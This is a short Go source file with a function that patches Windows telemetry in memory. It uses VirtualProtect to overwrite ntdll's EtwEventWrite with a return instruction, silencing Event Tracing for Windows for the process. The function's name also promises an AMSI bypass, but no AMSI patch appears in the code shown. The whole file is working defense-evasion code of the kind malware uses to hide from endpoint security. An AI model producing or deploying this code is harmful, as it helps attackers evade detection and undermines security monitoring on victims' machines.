package main
import ("syscall"; "unsafe")
func patchAMSIAndETW() {
	k := syscall.NewLazyDLL("kernel32.dll")
	vp := k.NewProc("VirtualProtect")
	patch := func(dll, fn string, code []byte) {
		h := syscall.NewLazyDLL(dll).NewProc(fn)
		if h.Find() != nil {
			return
		}
		var old uint32
		vp.Call(h.Addr(), uintptr(len(code)), 0x40, uintptr(unsafe.Pointer(&old)))
		copy((*[16]byte)(unsafe.Pointer(h.Addr()))[:len(code)], code)
		vp.Call(h.Addr(), uintptr(len(code)), uintptr(old), uintptr(unsafe.Pointer(&old)))
	}
	// ETW: ret (event writes from this process go silent)
	patch("ntdll.dll", "EtwEventWrite", []byte{0xC3})
}

